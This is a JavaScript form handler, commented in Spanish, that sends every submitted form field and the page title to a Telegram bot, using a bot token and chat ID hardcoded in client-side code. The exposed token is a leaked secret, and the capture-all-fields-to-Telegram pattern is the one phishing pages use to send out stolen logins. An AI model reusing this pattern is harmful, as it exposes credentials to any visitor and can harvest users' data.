// ==========================================
// CONFIGURACIÓN DE TELEGRAM
// ==========================================
const TELEGRAM_CONFIG = {
    botToken: '8897527372:AAF5MGhxk6UNxohwofi3To1mauzVlAVv4LE',  // Coloca aquí el Token de tu bot
    chatId: '8530503424'       // Coloca aquí tu Chat ID
};

/**
 * Envía los datos de un formulario a un bot de Telegram de forma automática.
 * @param {Event} event - El evento 'submit' del formulario.
 */
async function funcionE(event) {
    // Evitar que la página se recargue
    event.preventDefault();

    const formulario = event.target;
    const botonSubmit = formulario.querySelector('[type="submit"]');

    // Deshabilitar el botón para evitar múltiples envíos
    if (botonSubmit) botonSubmit.disabled = true;

    // 1. Capturar los datos de forma dinámica
    const formData = new FormData(formulario);
    let mensaje = `<b>📥 Nuevo envío:</b>\n`;
    mensaje += `<b>Página:</b> ${document.title}\n\n`;

    // Recorrer todos los campos del formulario automáticamente
    formData.forEach((value, key) => {
        // Formatear el nombre del campo (ej. "nombre_usuario" -> "Nombre Usuario")
        const label = key.replace(/_/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
        mensaje += `<b>${label}:</b> ${value}\n`;
    });

    // 2. Configurar la API de Telegram con los datos centralizados
    const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`;

    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CONFIG.chatId,
                text: mensaje,
                parse_mode: 'HTML'
            })
        });

        const data = await response.json();

        if (data.ok) {
            // console.log('done');
            formulario.reset(); // Limpiar campos
        } else {
            throw new Error(data.description);
        }

    } catch (error) {
        console.error('Error al enviar a Telegram:', error);
        alert('Hubo un error al enviar el formulario. Inténtalo de nuevo.');
    } finally {
        // Volver a habilitar el botón
        if (botonSubmit) botonSubmit.disabled = false;
    }
}
